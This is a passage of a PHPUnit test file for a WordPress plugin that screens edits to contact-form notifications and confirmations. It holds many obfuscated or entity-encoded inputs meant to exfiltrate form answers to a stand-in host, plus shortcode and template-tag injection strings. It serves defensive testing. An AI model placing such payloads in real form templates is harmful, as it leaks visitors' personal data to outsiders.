			'https://example.org@1234567/'                 => 'example.org@1234567',
			'https://example.org,x@1234567/'               => 'example.org,x@1234567',
			'<a href="https://example.org;@1234567/">x</a>' => 'https://example.org;@1234567',
			'https://example.org.other.example/'           => 'example.org.other.example',
			'https://my-example.org/'                      => 'my-example.org',
			'https://shop.example.org/'                    => 'shop.example.org',
			'https://example.organic/'                     => 'example.organic',
			'https:\\\\other.example\\x'                   => 'https://other.example/x',
			'\\\\other.example\\x'                         => '//other.example/x',
			'<a href="https:/\\other.example/">x</a>'      => 'https://other.example/',
			'https://example.org\\@other.example/'         => 'other.example',
			'HTTPS://OTHER.EXAMPLE/X'                      => 'HTTPS://OTHER.EXAMPLE/X',
			'WWW.Other.Example'                            => 'WWW.Other.Example',
			"https://other\u{FF0E}example/"                => 'https://other.example/',
			"other\u{3002}example"                         => 'other.example',
			"https:\u{FF0F}\u{FF0F}other/x"                => 'https://other/x',
			"\u{FF57}\u{FF57}\u{FF57}\u{FF0E}other.example" => 'www.other.example',
			"https://example.org\n.other.example/"         => 'other.example/',
			"https://\nother.example/"                     => 'other.example/',
			"<a href=\"https://example.org\n.other.example/\">x</a>" => 'https://example.org.other.example/',
			"<a href=\"ht\ntps://other.example/\">x</a>"   => 'https://other.example/',
			'<a href="https&colon;//other.example/">x</a>' => 'https://other.example/',
			'<a href="https:other.example">x</a>'          => 'https:other.example',
			'<a href="tel:+100200">x</a>'                  => 'tel:+100200',
			'Call tel:+100200'                             => 'tel:+100200',
			'sms:+100200'                                  => 'sms:+100200',
			'data:text/html,x'                             => 'data:text/html',
			'Write to someone@other.example'               => 'someone@other.example',
			'See 192.0.2.1/x'                              => '192.0.2.1/x',
			'http://192.0.2.1/'                            => 'http://192.0.2.1/',
			"\u{043F}\u{0440}\u{0438}\u{043C}\u{0435}\u{0440}.\u{0440}\u{0444}" => "\u{043F}\u{0440}\u{0438}\u{043C}\u{0435}\u{0440}.\u{0440}\u{0444}",
		);
		foreach ( $texts as $text => $address ) {
			foreach ( array( $mail, $end ) as $change ) {
				$asked = $this->update( $plugin, $id, array( $change + array( 'message' => $text ) ) );
				$this->assertWPError( $asked, $text );
				if ( 'site_switchboard_unsafe_html' === $asked->get_error_code() ) {
					continue;
				}
				$this->assertAsks( $asked, $text );
				$card = \RebelCode\SiteSwitchboard\Safety\Preview::decode( (string) Guard::get_approval( (int) $asked->get_error_data()['approval_id'] )['preview'] );
				$list = array_column( $card['lists'], 'items', 'label' )['New outside addresses'] ?? array();
				$this->assertStringContainsString( $address, implode( ' ', $list ), $text );
			}
		}
	}

	/** @dataProvider plugins */
	public function test_ordinary_text_does_not_ask( string $plugin ): void {
		$this->need( $plugin );
		$mail  = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$end   = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$field = '{field:' . $this->id_of( $plugin, 'name' ) . '}';
		foreach ( array(
			'Open 9:00-17:00, see example.org/contact',
			'Open 9:00-17:00, see example.org/contact, or call us.',
			"Hi $field,\n\nsee https://example.org. We answer in 1.5 days, e.g. on Monday...",
			'(https://example.org/help/?a=1&b=2#top), <a href="https://Example.org:443/a%20b">here</a> or "http://example.org/x".',
			"Tel: 100 200\nName:$field\nPersonal data: none. Price: 10.50/month and/or more",
			"She said \u{201C}yes.\u{201D} Thanks! \u{1F600}",
			"\u{540D}\u{524D}\u{306F}{$field}\u{3067}\u{3059}\u{3002}\u{3042}\u{308A}\u{304C}\u{3068}\u{3046}",
			'<p>Thanks</p><a href="https://example.org/thanks?a=1">Back</a>',
		) as $text ) {
			$id = $this->form( $plugin );
			foreach ( array( $mail, $end ) as $change ) {
				$result = $this->update( $plugin, $id, array( $change + array( 'message' => $text ) ) );
				$this->assertNotWPError( $result, $text . ( is_wp_error( $result ) ? $result->get_error_message() : '' ) );
			}
		}
	}

	/** @dataProvider plugins */
	public function test_ordinary_signs_pass_in_every_text( string $plugin ): void {
		$id = $this->form( $plugin );
		foreach ( array( 'R&D and AT&T', 'Fish & chips &amp; more', 'Open 9:00-17:00', 'See example.org/contact', "Only \u{20AC}10.50 or $12", "Thanks \u{1F600}", "Caf\u{E9} (new)" ) as $text ) {
			foreach ( array(
				array( 'action' => 'form', 'submit_text' => $text ),
				array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'name' ), 'label' => $text, 'placeholder' => $text ),
				array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ), 'subject' => $text, 'message' => "<p>$text</p>\n<p>{date}</p>" ),
				array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ), 'message' => $text ),
			) as $change ) {
				$this->assertOk( $this->update( $plugin, $id, array( $change ) ) );
			}
		}
	}

	/** A form of the tool's own with a name and an email field, and their IDs. */
	private function two_fields( string $plugin, array $over = array() ): array {
		$this->need( $plugin );
		$made = $this->assertOk( $this->create( $plugin, $over + array( 'fields' => array( array( 'type' => 'text', 'label' => 'Name' ), array( 'type' => 'email', 'label' => 'Email' ) ) ) ) );
		return array_merge( array( $made['form_id'] ), array_column( $made['new_fields'], 'id' ) );
	}

	/**
	 * The changes that put a text into the message of the email and the confirmation.
	 *
	 * @return array<int,array<string,string>>
	 */
	private function messages( string $plugin, int $id, string $text ): array {
		$form = $this->read( $plugin, $id );
		return array(
			array( 'action' => 'notification', 'notification' => (string) $form['notifications'][0]['id'], 'message' => $text ),
			array( 'action' => 'confirmation', 'confirmation' => (string) $form['confirmations'][0]['id'], 'message' => $text ),
		);
	}

	/**
	 * Tries each text as the message of the email and the confirmation, and lists those with which the plugin
	 * sent or showed an outside address with an answer in it.
	 *
	 * @param array<int,string> $texts With %s for the ID of the name field.
	 * @return array<int,string>
	 */
	private function leaks( string $plugin, string $code, array $texts ): array {
		$leaks = array();
		foreach ( $texts as $at => $text ) {
			list( $id, $name, $email ) = $this->two_fields( $plugin, array( 'title' => "Form $at" ) );
			$text                      = sprintf( $text, $name );
			foreach ( $this->messages( $plugin, $id, $text ) as $change ) {
				$result = $this->update( $plugin, $id, array( $change ) );
				$read   = $this->as_read( $this->submit( $plugin, $id, array( $name => 'visitor-answer', $email => 'v@other.example' ) ) );
				$this->assertStringContainsString( 'visitor-answer', $read, 'the plugin did send something' );
				if ( 1 === preg_match( '~other\.example/\S*visitor-answer~', $read ) ) {
					$leaks[] = $change['action'] . ': ' . $text;
				} elseif ( '' === $code ) {
					$this->assertOk( $result );
				} else {
					$this->assertRefused( $code, $result, $text );
				}
			}
		}
		$this->assertSame( 0, $this->count_rows( 'approvals' ) );
		return $leaks;
	}

	/** @dataProvider plugins */
	public function test_an_address_written_in_character_codes_gets_no_answer( string $plugin ): void {
		$texts = array(
			'&#60img src=&#34https&#58&#47&#47other&#46example&#47?e={field:%s}&#34&#62',
			'https&#58&#47&#47other&#46example&#47?e={field:%s}',
			'&#x68ttps&#x3A&#x2F&#x2Fother&#x2Eexample&#x2F?e={field:%s}',
			'https&amp;#58&amp;#47&amp;#47other&amp;#46example&amp;#47?e={field:%s}',
		);
		$this->assertSame( array(), $this->leaks( $plugin, 'character_code', $texts ) );
	}

	/** @dataProvider plugins */
	public function test_words_on_both_sides_of_a_block_never_close_up( string $plugin ): void {
		$texts = array(
			'other<br>.example/?e={field:%s}',
			'<p>other</p><p>.example/?e={field:%s}</p>',
			'<ul><li>other.</li><li>example/{field:%s}</li></ul>',
			'Gracias.<br>Atentamente,<br>{field:%s}',
			'<p>Tel:</p><p>{field:%s}</p>',
			'<ul><li>{date}</li><li>{field:%s}</li></ul>',
		);
		$this->assertSame( array(), $this->leaks( $plugin, '', $texts ) );
		$id = $this->form( $plugin );
		$this->assertAsks( $this->update( $plugin, $id, array( array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ), 'message' => 'other.example/<br><b>{field:' . $this->id_of( $plugin, 'name' ) . '}</b>' ) ) ), 'an outside address' );
	}

	/** @dataProvider plugins */
	public function test_character_codes_are_refused_in_every_text( string $plugin ): void {
		$id = $this->form_with_messages( $plugin, 'It&#8217;s in', 'x' );
		foreach ( array( '&#60b', 'It&#8217;s in', '&amp;#8217;', '&amp;amp;#x3c;', '&ltb', 'a &LT b', '&amp;lt b', '&quotb', 'R&amp D' ) as $text ) {
			foreach ( array(
				array( 'action' => 'form', 'title' => $text ),
				array( 'action' => 'form', 'submit_text' => $text ),
				array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'name' ), 'label' => $text ),
				array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'name' ), 'placeholder' => $text ),
				array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'team' ), 'choices' => array( 'Sales', $text ) ),
				array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ), 'subject' => $text ),
				array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ), 'message' => $text ),
				array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ), 'message' => $text ),
			) as $change ) {
				$result = $this->update( $plugin, $id, array( $change ) );
				$this->assertRefused( 'character_code', $result, $text );
				$this->assertStringContainsString( 'Type the character itself', $result->get_error_message() );
			}
		}
		if ( 'contact-form-7' !== $plugin ) {
			$this->assertRefused( 'bad_url', $this->update( $plugin, $id, array( array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ), 'url' => 'https://example.org/?a&#60' ) ) ) );
		}
	}

	/** @dataProvider plugins */
	public function test_a_fixed_space_in_the_old_text_hides_nothing( string $plugin ): void {
		$id  = $this->form_with_messages( $plugin, 'x', 'Thanks,&nbsp;we got it' );
		$end = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$this->assertOk( $this->update( $plugin, $id, array( $end + array( 'message' => 'Thanks, we have it' ) ) ) );
	}

	/** @dataProvider plugins */
	public function test_paragraphs_that_end_and_start_with_a_word_are_no_address( string $plugin ): void {
		$id   = $this->form( $plugin );
		$name = '{field:' . $this->id_of( $plugin, 'name' ) . '}';
		foreach ( array( '<p>We answer today.</p><p>Thanks for writing.</p>', "<p>Hello $name</p><p>We answer today.</p><p>Thanks.</p>", "Line one.<br>Line two, $name.<br>Line three." ) as $text ) {
			$this->assertOk( $this->update( $plugin, $id, array( array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ), 'message' => $text ) ) ) );
		}
	}

	private function card_of( \WP_Error $asked ): string {
		return (string) wp_json_encode( \RebelCode\SiteSwitchboard\Safety\Preview::decode( (string) Guard::get_approval( (int) $asked->get_error_data()['approval_id'] )['preview'] ), JSON_UNESCAPED_SLASHES );
	}

	/** @dataProvider plugins */
	public function test_moving_a_field_always_asks( string $plugin ): void {
		$id     = $this->form( $plugin );
		$before = $this->whole( $plugin, $id );
		foreach ( array( 'start', $this->id_of( $plugin, 'message' ) ) as $after ) {
			$this->assertAsks( $this->update( $plugin, $id, array( array( 'action' => 'move-field', 'field' => $this->id_of( $plugin, 'team' ), 'after' => $after ) ) ), $after );
		}
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
	}

	/** Two notifications that depend on the dropdown: one by its rules, one by a condition. */
	private function routed(): array {
		$over  = $this->gravity();
		$rule  = array( 'fieldId' => '3', 'operator' => 'is', 'value' => 's1' );
		$first = array( 'event' => 'form_submission', 'toType' => 'routing', 'to' => '', 'bcc' => '', 'routing' => array( $rule + array( 'email' => 'sales@example.com' ), array( 'value' => 'h1', 'email' => 'help@example.com' ) + $rule ) ) + $over['notifications']['n1'];

		$over['notifications'] = array(
			'n1' => $first,
			'n2' => array( 'id' => 'n2', 'name' => 'Boss', 'toType' => 'email', 'to' => 'boss@example.com', 'conditionalLogic' => array( 'actionType' => 'show', 'logicType' => 'all', 'rules' => array( $rule ) ) ) + $first,
		);
		return $over;
	}

	public function test_a_move_does_not_switch_off_the_routing_of_gravity_forms_unasked(): void {
		$over             = $this->routed();
		$over['fields'][] = array( 'id' => 9, 'type' => 'section', 'label' => 'More', 'conditionalLogic' => array( 'actionType' => 'show', 'logicType' => 'all', 'rules' => array( array( 'fieldId' => '1', 'operator' => 'is', 'value' => 'never' ) ) ) );
		$id               = $this->form( 'gravity-forms', $over );
		$answers          = array( '1' => 'Jane', '2' => 'v@other.example', '3' => 's1' );
		$this->assertSame( array( 'sales@example.com', 'boss@example.com' ), array_column( $this->submit( 'gravity-forms', $id, $answers )['mails'], 'to' ) );
		$move   = array( array( 'action' => 'move-field', 'field' => '3', 'after' => '9' ) );
		$result = $this->update( 'gravity-forms', $id, $move );
		$this->assertSame( array( 'sales@example.com', 'boss@example.com' ), array_column( $this->submit( 'gravity-forms', $id, $answers )['mails'], 'to' ) );
		$this->assertAsks( $result );
		$this->approved( 'gravity-forms', $id, $move );
		$this->assertSame( array(), $this->submit( 'gravity-forms', $id, $answers )['mails'], 'why it asks' );
	}

	/** @dataProvider plugins */
	public function test_no_new_square_bracket_gets_into_any_text( string $plugin ): void {
		if ( 'contact-form-7' === $plugin ) {
			$this->assertTrue( true, 'its own tags are square brackets, which have their own tests' );
			return;
		}
		$ran = static function (): string {
			return 'SHORTCODE-RAN';
		};
		add_shortcode( 'a:b', $ran );
		add_shortcode( "\u{E9}t\u{E9}", $ran );
		list( $id, $name, $email ) = $this->two_fields( $plugin );
		$texts = array( '[a:b]', "[\u{E9}t\u{E9}]", '[later]', '[later', '[/later]', '[[later]]', '&lsqb;later]', 'See [1]' );
		foreach ( $texts as $text ) {
			foreach ( $this->messages( $plugin, $id, "$text {field:$name}" ) as $change ) {
				$result = $this->update( $plugin, $id, array( $change ) );
				add_shortcode( 'later', $ran );
				$this->assertStringNotContainsString( 'SHORTCODE-RAN', $this->as_read( $this->submit( $plugin, $id, array( $name => 'Jane', $email => 'v@other.example' ) ) ), $text );
				remove_shortcode( 'later' );
				$this->assertRefused( 'tag_not_allowed', $result, $text );
			}
		}
		$old = $this->form( $plugin, 'gravity-forms' === $plugin ? array( 'description' => 'Now [Us]' ) + $this->gravity() : array( 'settings' => array( 'form_desc' => 'Now [Us]' ) ) );
		$this->assertOk( $this->update( $plugin, $old, array( array( 'action' => 'form', 'description' => 'Then [Us]' ) ) ) );
		foreach ( $texts as $text ) {
			foreach ( array(
				array( 'action' => 'form', 'title' => $text ),
				array( 'action' => 'form', 'description' => $text ),
				array( 'action' => 'form', 'submit_text' => $text ),
				array( 'action' => 'change-field', 'field' => '1', 'label' => $text ),
				array( 'action' => 'change-field', 'field' => '1', 'help' => $text ),
				array( 'action' => 'change-field', 'field' => '1', 'placeholder' => $text ),
				array( 'action' => 'change-field', 'field' => '3', 'choices' => array( 'Sales', $text ) ),
				array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ), 'name' => $text ),
				array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ), 'subject' => $text ),
			) as $change ) {
				$this->assertRefused( 'tag_not_allowed', $this->update( $plugin, $old, array( $change ) ), $text . wp_json_encode( $change ) );
			}
		}
	}

	public function test_a_label_brings_no_square_bracket_into_a_gravity_tag(): void {
		$over                       = $this->gravity();
		$over['fields'][1]['label'] = 'Your [gallery]';
		$id                         = $this->form( 'gravity-forms', $over );
		$this->assertOk( $this->update( 'gravity-forms', $id, array( array( 'action' => 'confirmation', 'confirmation' => 'c1', 'message' => 'For {field:2}' ) ) ) );
		$this->assertSame( 'For {Your gallery:2}', $this->whole( 'gravity-forms', $id )['confirmations']['c1']['message'] );
	}

	/** @dataProvider plugins */
	public function test_tags_a_visitor_types_are_not_filled_in( string $plugin ): void {
		list( $id, $name, $email ) = $this->two_fields( $plugin );
		$form    = $this->read( $plugin, $id );
		$mail    = array( 'action' => 'notification', 'notification' => (string) $form['notifications'][0]['id'] );
		$end     = array( 'action' => 'confirmation', 'confirmation' => (string) $form['confirmations'][0]['id'] );
		$answers = array(
			$name  => '{admin_email} &#123;admin_email} {user_ip} {ip} [_site_admin_email] [admin]',
			$email => 'contact-form-7' === $plugin ? 'v@other.example' : '{admin_email}@other.example',
		);
		add_shortcode(
			'admin',
			static function (): string {
				return 'admin@example.com';
			}
		);
		$this->assertOk( $this->update( $plugin, $id, array( $mail + array( 'message' => "By {field:$name} on {date}" ), $end + array( 'message' => "Thanks {field:$name} on {date}" ) ) ) );
		$refused = array();
		if ( 'wpforms' === $plugin ) {
			foreach ( array( "By {field:$name}", 'By {field_id="1"}', 'By &lcub;field_id="1"}' ) as $subject ) {
				$refused[] = $mail + array( 'subject' => $subject );
			}
		} else {
			$this->assertOk( $this->update( $plugin, $id, array( $mail + array( 'subject' => "By {field:$name}" ) ) ) );
		}
		array_push( $refused, $end + array( 'message' => 'You sent {all_fields}' ), $mail + array( 'subject' => 'All {all_fields}' ) );
		foreach ( array_merge( array( null ), $refused ) as $change ) {
			$result = $change ? $this->update( $plugin, $id, array( $change ) ) : null;
			$sent   = $this->submit( $plugin, $id, $answers );
			$this->assertCount( 1, $sent['mails'] );
			$reply = preg_grep( '/^reply-to:/i', is_array( $sent['mails'][0]['headers'] ) ? $sent['mails'][0]['headers'] : explode( "\r\n", $sent['mails'][0]['headers'] ) );
			$this->assertSame( array( 'Reply-To: ' . $answers[ $email ] ), array_values( $reply ) );
			$this->assertStringNotContainsString( 'admin@example.com', $this->as_read( $sent ), wp_json_encode( $change ) );
			if ( $change ) {
				$this->assertRefused( 'tag_not_allowed', $result, wp_json_encode( $change ) );
			}
		}
		if ( 'wpforms' === $plugin ) {
			$old = $this->form( 'wpforms', array( 'settings' => array( 'notifications' => array( '1' => array( 'subject' => 'By {field_id="1"}' ) ) ) ) );
			$result = $this->update( 'wpforms', $old, array( array( 'action' => 'notification', 'notification' => '1', 'subject' => 'From {field_id="1"}' ) ) );
			$this->assertRefused( 'tag_not_allowed', $result );
			$this->assertStringContainsString( 'in the message instead', $result->get_error_message() );
			$this->assertRefused( 'tag_not_allowed', $this->create( 'wpforms', array( 'notification' => array( 'subject' => 'By {field:1}' ) ) ) );
		}
	}

	public function test_contact_form_7_keeps_what_else_stands_in_a_label(): void {
		$note = '<small>We follow <a href="https://example.org/privacy">our policy</a></small>';
		$form = "<label>Mail $note\n [email mail2]</label>\n<label>Phone <span class=\"wide\">[tel phone]</span></label>\n<label>Note [text note] (kept private)</label>\n<label>Two [text one] [my-tag]</label>\n<fieldset><legend>Pick <em>one</em></legend>[radio pick \"A\" \"B\"]</fieldset>\n[acceptance ok] I accept <a href=\"https://example.org/terms\">the terms</a> [/acceptance]\n<label class=\"x\">Plain [text plain]</label>\n<fieldset><legend>Color</legend>\n[radio color \"A\" \"B\"]</fieldset>\n[submit \"Go\"]";
		$id   = $this->form( 'contact-form-7', array( 'form' => $form, 'mail' => array( 'body' => 'x', 'additional_headers' => '' ) + $this->cf7()['mail'] ) + $this->cf7() );
		$show = static function () use ( $id ): string {
			return (string) preg_replace( '/-o\d+/', '', do_shortcode( '[contact-form-7 id="' . $id . '"]' ) );
		};
		$page = $show();
		$this->assertStringContainsString( 'our policy</a>', $page );
		foreach ( array( 'mail2', 'phone', 'note', 'one', 'pick', 'ok' ) as $field ) {
			foreach ( array( array( 'action' => 'change-field', 'label' => 'New' ), array( 'action' => 'remove-field' ), array( 'action' => 'move-field', 'after' => 'plain' ) ) as $change ) {
				$result = $this->update( 'contact-form-7', $id, array( $change + array( 'field' => $field ) ) );
				if ( is_wp_error( $result ) && 'site_switchboard_approval_required' === $result->get_error_code() ) {
					$this->approve( $result );
					$this->update( 'contact-form-7', $id, array( $change + array( 'field' => $field ) ) );
				}
				$this->assertSame( $page, $show(), $field . wp_json_encode( $change ) );
				$this->assertRefused( 'unclear_template', $result, $field );
				$this->assertStringContainsString( 'form editor', $result->get_error_message() );
			}
		}
		$this->assertOk( $this->update( 'contact-form-7', $id, array( array( 'action' => 'change-field', 'field' => 'mail2', 'required' => true, 'placeholder' => 'you' ), array( 'action' => 'change-field', 'field' => 'plain', 'label' => 'Simple' ), array( 'action' => 'change-field', 'field' => 'color', 'label' => 'Tint' ) ) ) );
		$this->assertStringContainsString( 'our policy</a>', $show() );
		$this->approved( 'contact-form-7', $id, array( array( 'action' => 'remove-field', 'field' => 'plain' ), array( 'action' => 'remove-field', 'field' => 'color' ) ) );
		$this->assertStringNotContainsString( 'Simple', $show() );
		$this->assertStringNotContainsString( 'fieldset class="x"', $show() );
	}

	public function test_a_renamed_choice_names_the_notification_and_the_address_it_was_for(): void {
		$cases = array(
			'gravity-forms'  => array( $this->routed(), array( 'The choice "Sales" decides who gets the notification "Admin". This change affects sales@example.com.', 'The choice "Sales" decides who gets the notification "Boss". This change affects boss@example.com.' ), array( 'sales@example.com', 'boss@example.com' ), array( '1' => 'Jane', '2' => 'v@other.example', '3' => 's1' ) ),
			'contact-form-7' => array( array( 'mail' => array( 'recipient' => '[team]', 'attachments' => '' ) + $this->cf7()['mail'] ) + $this->cf7(), array( 'The choice "Sales" decides who gets the notification "Mail". This change affects sales@example.com.' ), array( 'sales@example.com' ), array( 'your-name' => 'Jane', 'your-email' => 'v@other.example', 'team' => 'Sales' ) ),
		);
		foreach ( $cases as $plugin => list( $over, $lines, $addresses, $answers ) ) {
			$id = $this->form( $plugin, $over );
			$this->assertSame( $addresses, array_column( $this->submit( $plugin, $id, $answers )['mails'], 'to' ), 'they get it now' );
			$asked = $this->update( $plugin, $id, array( array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'team' ), 'choices' => array( 'Buyers', 'Help' ) ) ) );
			$this->assertAsks( $asked );
			$card = $this->card_of( $asked );
			foreach ( $lines as $line ) {
				$this->assertStringContainsString( trim( (string) wp_json_encode( $line, JSON_UNESCAPED_SLASHES ), '"' ), $card );
				$this->assertStringContainsString( strtok( $line, '.' ) . '.', $asked->get_error_message() );
			}
			$this->assertStringNotContainsString( 'This change affects', $asked->get_error_message() );
			$this->assertOnlyTheCardShows( $addresses, $asked );
			$this->assertStringNotContainsString( 'help@example.com', $card );
		}
	}

	public function test_a_guessed_choice_that_routes_mail_gets_the_same_answer_right_or_wrong(): void {
		$over                                    = $this->routed();
		$over['fields'][2]['choices'][0]['text'] = 'owner@example.com';
		$id                                      = $this->form( 'gravity-forms', $over );
		$answers                                 = array();
		foreach ( array( 'owner@example.com', 'other@example.com' ) as $guess ) {
			$answers[] = $this->answer( $this->update( 'gravity-forms', $id, array( array( 'action' => 'change-field', 'field' => '3', 'choices' => array( $guess, 'Help' ) ) ) ) );
		}
		$this->assertSame( $answers[1], $answers[0] );
	}

	public function test_a_text_that_could_not_be_checked_is_refused(): void {
		$this->assertSame( '', FormsText::whole( '' ) );
		$this->expectExceptionMessage( 'too long or too complex to check' );
		FormsText::whole( null );
	}

	/** @dataProvider plugins */
	public function test_a_tag_the_owner_put_in_an_attribute_stays_in_that_one_only( string $plugin ): void {
		$own  = $this->own_tag( $plugin );
		$link = "<a href='https://example.org/u/$own'>you</a>";
		$id   = $this->form_with_messages( $plugin, 'x', 'Old ' . $link );
		$end  = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		foreach ( array( "<a href='https://example.org/v/$own'>you</a>", "<img src='https://example.org/u/$own'>", "$link https://example.org/$own" ) as $text ) {
			$this->assertWPError( $this->update( $plugin, $id, array( $end + array( 'message' => $text ) ) ), $text );
		}
		$this->assertOk( $this->update( $plugin, $id, array( $end + array( 'message' => 'New ' . $link ) ) ) );
	}

	public function test_a_tag_of_the_owner_in_a_label_or_help_text_does_not_move_into_an_address(): void {
		$over                             = $this->gravity();
		$over['fields'][0]['label']       = 'For {Email:2}';
		$over['fields'][0]['description'] = 'For {Email:2}';
		$over['description']              = 'For {Email:2}';
		$id                               = $this->form( 'gravity-forms', $over );
		$link                             = '<a href="https://example.org/{Email:2}">x</a>';
		foreach ( array( array( 'action' => 'form', 'description' => $link ), array( 'action' => 'change-field', 'field' => '1', 'label' => $link ), array( 'action' => 'change-field', 'field' => '1', 'help' => $link ) ) as $change ) {
			$this->assertRefused( 'unsafe_html', $this->update( 'gravity-forms', $id, array( $change ) ), wp_json_encode( $change ) );
		}
		$this->assertOk( $this->update( 'gravity-forms', $id, array( array( 'action' => 'change-field', 'field' => '1', 'label' => 'Now for {Email:2}' ) ) ) );
	}

	/** @dataProvider plugins */
	public function test_a_new_outside_address_in_a_text_asks_and_the_owner_reads_all_of_it( string $plugin ): void {
		$id    = $this->form_with_messages( $plugin, 'x', 'See https://partner.example/ or <a href="https://example.org/a">us</a>' );
		$mail  = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$end   = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$label = array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'name' ) );
		$texts = array(
			'<a href="https://other.example/pay?to=1&amp;x=2">pay</a>' => 'https://other.example/pay?to=1&x=2',
			'<a href="mailto:pay@other.example">x</a>' => 'mailto:pay@other.example',
			'Go to https://other.example/pay?to=1.' => 'https://other.example/pay?to=1',
			'Go to www.other.example/pay' => 'www.other.example/pay',
			'Go to other.example' => 'other.example',
			'Go to https://oth<b>er.exam</b>ple/pay' => 'https://other.example/pay',
			"Go to pay\u{200B}.other\u{200B}.example" => 'pay.other.example',
			'https://example.org@other.example/' => 'example.org@other.example',
			'https://example.org.other.example/' => 'example.org.other.example',
			'https://partner.example/new' => 'https://partner.example/new',
		);
		foreach ( $texts as $text => $address ) {
			foreach ( array( $mail + array( 'message' => $text ), $end + array( 'message' => $text ) ) as $change ) {
				$asked = $this->update( $plugin, $id, array( $change ) );
				$this->assertAsks( $asked, $text );
				$card = \RebelCode\SiteSwitchboard\Safety\Preview::decode( (string) Guard::get_approval( (int) $asked->get_error_data()['approval_id'] )['preview'] );
				$list = array_column( $card['lists'], 'items', 'label' )['New outside addresses'] ?? array();
				$this->assertStringContainsString( $address, implode( ' ', $list ), $text );
			}
			$this->assertAsks( $this->create( $plugin, array( 'notification' => array( 'message' => $text ) ) ), $text );
		}
		$this->assertAsks( $this->update( $plugin, $id, array( $label + array( 'label' => '<a href="https://other.example/">x</a>' ) ) ) );
		$this->assertOk( $this->update( $plugin, $id, array( $end + array( 'message' => 'Now see https://partner.example/ or <a href="https://example.org/b">us</a>' ) ) ) );
	}

	/** @dataProvider plugins */
	public function test_refusals_quote_stored_text_masked( string $plugin ): void {
		$over = array(
			'gravity-forms'  => $this->gravity(),
			'contact-form-7' => array( 'form' => str_replace( ' Your name', ' Ask jane.doe@example.com', $this->cf7()['form'] ) ),
			'wpforms'        => array(
				'fields'   => array( '1' => array( 'label' => 'Ask jane.doe@example.com' ) ),
				'settings' => array( 'notifications' => array( '1' => array( 'notification_name' => 'To jane.doe@example.com' ) ) ),
			),
		);
		$over['gravity-forms']['fields'][0]['label']        = 'Ask jane.doe@example.com';
		$over['gravity-forms']['notifications']['n1']['name'] = 'To jane.doe@example.com';
		$id     = $this->form( $plugin, $over[ $plugin ] );
		$change = array( 'action' => 'remove-field', 'field' => $this->id_of( $plugin, 'name' ) );
		foreach ( array( array( $change ), array( array( 'action' => 'form', 'submit_text' => 'x' ), $change ) ) as $changes ) {
			$result = $this->update( $plugin, $id, $changes );
			$this->assertRefused( 'field_in_use', $result );
			$this->assertStringNotContainsString( 'jane.doe', $this->answer( $result ) );
			$this->assertStringContainsString( 'Ask j***@e***.com', $result->get_error_message() );
		}
	}

	/** @dataProvider plugins */
	public function test_a_guessed_address_gets_the_same_answer_right_or_wrong( string $plugin ): void {
		$id    = $this->form_with_messages( $plugin, 'Write to owner@example.com', 'Call owner@example.com or see <a href="https://example.org/?k=right">us</a>' );
		$mail  = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$end   = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$reply = array( $mail + array( 'reply_to' => 'owner@example.com' ) );
		$this->approve( $this->update( $plugin, $id, $reply ) );
		$this->assertOk( $this->update( $plugin, $id, $reply ) );
		$before = $this->whole( $plugin, $id );
		$cases  = array(
			array( $mail, 'to', array( 'owner@example.com' ), array( 'other@example.com' ) ),
			array( $mail, 'add_to', array( 'owner@example.com' ), array( 'other@example.com' ) ),
			array( $mail, 'reply_to', 'owner@example.com', 'other@example.com' ),
			array( $mail, 'message', 'Write to owner@example.com', 'Write to other@example.com' ),
			array( $end, 'message', 'Call owner@example.com or see <a href="https://example.org/?k=right">us</a>', 'Call owner@example.com or see <a href="https://example.org/?k=wrong">us</a>' ),
			array( $end, 'message', 'Call owner@example.com or see <a href="https://example.org/?k=right">us</a>', 'Call other@example.com or see <a href="https://example.org/?k=right">us</a>' ),
		);
		foreach ( $cases as list( $change, $key, $right, $wrong ) ) {
			$asked = $this->update( $plugin, $id, array( $change + array( $key => $right ) ) );
			$this->assertAsks( $asked, $key );
			$this->assertSame( $this->answer( $this->update( $plugin, $id, array( $change + array( $key => $wrong ) ) ) ), $this->answer( $asked ), $key );
			$this->approve( $asked );
			$this->assertRefused( 'no_change', $this->update( $plugin, $id, array( $change + array( $key => $right ) ) ), 'only now' );
		}
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
	}

	/** @dataProvider plugins */
	public function test_creating_does_not_tell_the_admin_address( string $plugin ): void {
		$this->need( $plugin );
		$right = $this->create( $plugin, array( 'notification' => array( 'to' => array( 'admin@example.com' ), 'reply_to' => 'admin@example.com' ) ) );
		$wrong = $this->create( $plugin, array( 'notification' => array( 'to' => array( 'alice@example.com' ), 'reply_to' => 'alice@example.com' ) ) );
		$this->assertAsks( $right );
		$this->assertSame( $this->answer( $wrong ), $this->answer( $right ) );
	}

	/** @dataProvider plugins */
	public function test_a_guessed_redirect_gets_the_same_answer_right_or_wrong( string $plugin ): void {
		if ( 'contact-form-7' === $plugin ) {
